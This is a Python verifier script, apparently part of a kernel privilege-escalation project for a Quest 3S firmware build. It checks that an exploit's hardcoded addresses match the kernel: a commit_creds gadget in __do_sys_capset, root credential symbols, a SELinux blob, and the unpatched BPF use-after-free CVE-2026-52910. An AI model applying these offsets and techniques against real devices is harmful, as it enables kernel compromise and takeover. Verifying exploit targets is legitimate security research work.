#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""Static verifier for the Quest 3S build 4183210031400610 kernel.

Checks the exact symbols, instructions, call targets and data used by
exploit/kn_52910_quest3s.c against the reconstructed vmlinux.

Requirements: pip install pyelftools capstone
Usage: python tools/verify_target.py fw/vmlinux.elf[.gz] [exploit/kn_52910_quest3s.c]
"""
import gzip
import io
import pathlib
import re
import sys
from elftools.elf.elffile import ELFFile
from capstone import Cs, CS_ARCH_ARM64, CS_MODE_LITTLE_ENDIAN

# Linked addresses (KASLR slide 0 in vmlinux.elf)
SYMS = {
    "sk_reuseport_prog_free": 0xffffffc008f4e13c,
    "__bpf_prog_put": 0xffffffc008381398,
    "bpf_prog_free": 0xffffffc00837dafc,
    "bpf_prog_run_save_cb.59604": 0xffffffc008f65b7c,
    "reuseport_select_sock": 0xffffffc008f65994,
    "reuseport_attach_prog": 0xffffffc008f6621c,
    "reuseport_detach_prog": 0xffffffc008f660cc,
    "__do_sys_capset": 0xffffffc0081dbdd8,
    "commit_creds": 0xffffffc00820b6cc,
    "begin_new_exec": 0xffffffc0084fa840,
    "posix_cpu_timers_exit": 0xffffffc0082c085c,
    "exit_itimers": 0xffffffc0082bf100,
    "root_user": 0xffffffc00a7083f8,
    "init_user_ns": 0xffffffc00a8410d8,
    "init_groups": 0xffffffc00a7083f0,
}

KN_TARGET = 0xffffffc0081dbfc8       # mov x0,x20; bl commit_creds
KN_SELINUX_BLOB = 0xffffffc009632cd4  # {osid=0, sid=1, 0, 0, 0, 0}
KERNEL_RELEASE = b"5.10.252-ge3ce31dc3774"


class Vmlinux:
    def __init__(self, path):
        if path.endswith(".gz"):
            self.f = io.BytesIO(gzip.open(path, "rb").read())
        else:
            self.f = open(path, "rb")
        self.elf = ELFFile(self.f)
        self.syms = {}
        self.funcs = []
        symtab = self.elf.get_section_by_name(".symtab")
        for s in symtab.iter_symbols():
            name, addr = s.name, s["st_value"]
            if not name or not addr:
                continue
            self.syms.setdefault(name, addr)
            if s["st_info"]["type"] in ("STT_FUNC", "STT_NOTYPE") and not name.startswith("$"):
                self.funcs.append((addr, name))
        self.funcs.sort()
        self.sections = []
        for sec in self.elf.iter_sections():
            if sec["sh_addr"] and sec["sh_size"] and sec["sh_type"] == "SHT_PROGBITS":
                self.sections.append((sec["sh_addr"], sec["sh_addr"] + sec["sh_size"],
                                      sec.name, sec.data()))
        self.md = Cs(CS_ARCH_ARM64, CS_MODE_LITTLE_ENDIAN)
        self.md.detail = True

    def read(self, addr, n):
        for start, end, _name, data in self.sections:
            if start <= addr and addr + n <= end:
                return data[addr - start:addr - start + n]
        raise SystemExit(f"verify: no data at {addr:#x}..{addr + n:#x}")

    def name_at(self, addr):
        best = None
        for a, name in self.funcs:
            if a > addr:
                break
            best = (a, name)
        if best and addr - best[0] < 0x4000:
            return best[1] if addr == best[0] else f"{best[1]}+0x{addr - best[0]:x}"
        return None

    def calls(self, start, stop_at_ret=False, maxins=400):
        code = self.read(start, maxins * 4)
        out = []
        for ins in self.md.disasm(code, start):
            if ins.mnemonic == "bl":
                # capstone reports the absolute target as a signed 64-bit value
                tgt = ins.operands[0].imm & ((1 << 64) - 1)
                out.append((ins.address, tgt, self.name_at(tgt) or f"{tgt:#x}"))
            if stop_at_ret and ins.mnemonic == "ret":
                break
            if len(out) > maxins:
                break
        return out


def main() -> int:
    path = sys.argv[1] if len(sys.argv) > 1 else "fw/vmlinux.elf"
    k = Vmlinux(path)
    ok = 0
    failed = []

    def check(cond, msg):
        nonlocal ok
        if cond:
            ok += 1
            print(f"ok   {msg}")
        else:
            failed.append(msg)
            print(f"FAIL {msg}")

    def insn(addr, mnemonic, op_str):
        code = k.read(addr, 4)
        ins = next(k.md.disasm(code, addr), None)
        good = ins is not None and ins.mnemonic == mnemonic and ins.op_str == op_str
        got = f"{ins.mnemonic} {ins.op_str}".strip() if ins else "(no insn)"
        check(good, f"{addr:#x}: {mnemonic} {op_str}  [got {got}]".replace("  [", " ["))

    # --- symbols -----------------------------------------------------
    for name, addr in SYMS.items():
        got = k.syms.get(name)
        check(got == addr, f"symbol {name} == {addr:#x}" + ("" if got == addr else f" (got {got:#x})" if got else " (missing)"))

    # --- capset gadget used as bpf_func ------------------------------
    check(k.syms.get("__do_sys_capset") is not None and
          KN_TARGET == k.syms["__do_sys_capset"] + 0x1f0,
          "gadget is __do_sys_capset+0x1f0")
    insn(KN_TARGET, "mov", "x0, x20")
    insn(KN_TARGET + 4, "bl", f"#{SYMS['commit_creds']:#x}")
    insn(KN_TARGET + 8, "mov", "x0, xzr")
    insn(KN_TARGET + 12, "b", f"#{KN_TARGET - 0x19c:#x}")  # 0xffffffc0081dbe2c

    # epilogue the gadget branches to; must match the bpf frame layout
    ep = 0xffffffc0081dbe2c
    insn(ep + 0x00, "mrs", "x8, sp_el0")
    insn(ep + 0x08, "ldur", "x9, [x29, #-8]")
    insn(ep + 0x14, "ldp", "x20, x19, [sp, #0x60]")
    insn(ep + 0x18, "ldp", "x22, x21, [sp, #0x50]")
    insn(ep + 0x1c, "ldp", "x29, x30, [sp, #0x40]")
    insn(ep + 0x20, "ldr", "x30, [x18, #-8]!")
    insn(ep + 0x24, "add", "sp, sp, #0x70")
    insn(ep + 0x28, "autiasp", "")
    insn(ep + 0x2c, "ret", "")

    # --- bpf_prog_run_save_cb.59604 (calls bpf_func with x20 = prog) --
    f = SYMS["bpf_prog_run_save_cb.59604"]
    insn(f + 0x00, "paciasp", "")
    insn(f + 0x04, "sub", "sp, sp, #0x70")
    insn(f + 0x0c, "stp", "x29, x30, [sp, #0x30]")
    insn(f + 0x10, "add", "x29, sp, #0x30")
    insn(f + 0x1c, "stp", "x20, x19, [sp, #0x60]")
    insn(f + 0x64, "ldr", "x8, [x20, #0x30]")
    insn(f + 0x6c, "blr", "x8")

    # --- reuseport_select_sock (bare pointer load, no refcount) -------
    r = SYMS["reuseport_select_sock"]
    insn(r + 0x40, "ldar", "x23, [x9]")          # 0x...59d4: prog = reuse->prog
    insn(r + 0x68, "ldr", "w9, [x23, #4]")       # 0x...59fc: type = prog->type
    insn(r + 0x6c, "cmp", "w9, #0x15")
    insn(r + 0x70, "b.ne", f"#{r + 0x9c:#x}")    # 0x...5a30: generic path
    insn(r + 0x8c, "bl", "#0xffffffc008f5c78c")   # bpf_run_sk_reuseport (type 21)
    insn(r + 0x124, "bl", f"#{f:#x}")            # 0x...5ab8: generic path call
    insn(r + 0x128, "ldr", "x8, [x21, #0xd8]")   # 0x...5abc: SCS return site

    # type-21 premise: w20 (hash) is copied to x20 before the type test and
    # bpf_run_sk_reuseport does not change x20 before its blr x8
    insn(r + 0x58, "mov", "w20, w1")             # 0x...59ec: x20 = hash
    insn(f + 0x34, "mov", "x20, x0")             # 0x...5bb0: x20 = prog (generic path)
    rsr = 0xffffffc008f5c78c
    check(k.syms.get("bpf_run_sk_reuseport") == rsr,
          "symbol bpf_run_sk_reuseport == 0xffffffc008f5c78c")
    code = k.read(rsr, 0x80 * 4)
    blr_addr = None
    x20_written = False
    for ins in k.md.disasm(code, rsr):
        _, wr = ins.regs_access()
        if {k.md.reg_name(x) for x in wr} & {"x20", "w20"}:
            x20_written = True
        if ins.mnemonic == "blr":
            blr_addr = ins.address
            break
    check(blr_addr == 0xffffffc008f5c7f4 and not x20_written,
          "bpf_run_sk_reuseport keeps x20 (= hash) up to blr x8 at 0xffffffc008f5c7f4")

    # --- CVE-2026-52910: synchronous free, no RCU grace period --------
    sf = SYMS["sk_reuseport_prog_free"]
    insn(sf + 0x18, "ldr", "w8, [x0, #4]")
    insn(sf + 0x20, "cmp", "w8, #1")
    insn(sf + 0x28, "cmp", "w8, #0x15")
    insn(sf + 0x34, "bl", f"#{SYMS['__bpf_prog_put']:#x}")
    insn(sf + 0x58, "bl", f"#{SYMS['bpf_prog_free']:#x}")
    calls = k.calls(sf, stop_at_ret=True)
    names = [nm for _a, _t, nm in calls]
    check(not any("rcu" in nm for nm in names),
          "sk_reuseport_prog_free has no RCU call (CVE-2026-52910 unpatched)")
    check(any(nm.startswith("__bpf_prog_put") for nm in names) and
          any(nm.startswith("bpf_prog_free") for nm in names),
          "sk_reuseport_prog_free calls __bpf_prog_put / bpf_prog_free directly")
    for fn in ("reuseport_attach_prog", "reuseport_detach_prog"):
        a = SYMS[fn]
        cn = [nm for _a, _t, nm in k.calls(a, stop_at_ret=True)]
        check(any(nm.startswith("__bpf_prog_put") for nm in cn) and
              not any("rcu" in nm for nm in cn),
              f"{fn} has the inlined synchronous free and no RCU call")

    # --- CVE-2026-98260: patched (posix timers flushed before exec) ----
    bn = SYMS["begin_new_exec"]
    calls = k.calls(bn, stop_at_ret=False, maxins=1500)
    names = [nm for _a, _t, nm in calls]
    check(any(nm.startswith("posix_cpu_timers_exit") for nm in names),
          "begin_new_exec calls posix_cpu_timers_exit (CVE-2026-98260 patched)")
    check(any(nm.startswith("exit_itimers") for nm in names),
          "begin_new_exec calls exit_itimers (CVE-2026-98260 patched)")
    check(k.syms.get("exec_mmap") == 0xffffffc0084fae0c,
          "symbol exec_mmap == 0xffffffc0084fae0c")

    def call_at(prefix):
        for a, _t, nm in calls:
            if nm.startswith(prefix):
                return a
        return None

    order = (call_at("posix_cpu_timers_exit"), call_at("exit_itimers"),
             call_at("exec_mmap"))
    check(all(order) and order[0] < order[1] < order[2],
          "posix_cpu_timers_exit and exit_itimers run before exec_mmap")

    # --- exploit source constants vs the kernel ------------------------
    repo = pathlib.Path(__file__).resolve().parents[1]
    ex_path = (pathlib.Path(sys.argv[2]) if len(sys.argv) > 2 else
               repo / "exploit" / "kn_52910_quest3s.c")
    if not ex_path.exists():
        raise SystemExit(f"verify: exploit source not found: {ex_path}")
    try:
        shown = ex_path.resolve().relative_to(repo).as_posix()
    except ValueError:
        shown = ex_path.as_posix()
    print(f"exploit source: {shown}")
    src = ex_path.read_text(encoding="utf-8-sig", errors="replace")

    def cdef(name):
        m = re.search(r"#define\s+" + name + r"\s+(0x[0-9a-fA-F]+)ULL", src)
        return int(m.group(1), 16) if m else None

    ex_target = cdef("KN_TARGET")
    ex_sel = cdef("KN_SELINUX_BLOB")
    ex_root = cdef("KN_ROOT_USER")
    ex_userns = cdef("KN_INIT_USERNS")
    ex_groups = cdef("KN_INIT_GROUPS")
    m = re.search(r"kn_fake \+ 0x04\)\s*=\s*(\d+)u", src)
    fake_type = int(m.group(1)) if m else None

    check(ex_target is not None and ex_target == KN_TARGET and
          ex_target == SYMS["__do_sys_capset"] + 0x1f0,
          "exploit KN_TARGET is the verified __do_sys_capset+0x1f0 gadget")
    check(ex_sel is not None and k.read(ex_sel, 8) == bytes.fromhex("0000000001000000"),
          "exploit KN_SELINUX_BLOB points at the {osid=0, sid=1} blob")
    check(ex_root == k.syms["root_user"] and ex_userns == k.syms["init_user_ns"] and
          ex_groups == k.syms["init_groups"],
          "exploit root_user / init_user_ns / init_groups match kernel symbols")
    check(fake_type == 1,
          "exploit forged page type/uid is 1 (BPF_PROG_TYPE_SOCKET_FILTER)")
    check(re.search(r"getuid\(\)\s*==\s*1", src) is not None,
          "exploit win check is getuid() == 1")
    check(any(KERNEL_RELEASE in data for _s, _e, _n, data in k.sections),
          "kernel release string 5.10.252-ge3ce31dc3774 present")

    print(f"\n{ok} checks passed, {len(failed)} failed")
    if failed:
        for m in failed:
            print(f"  - {m}")
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
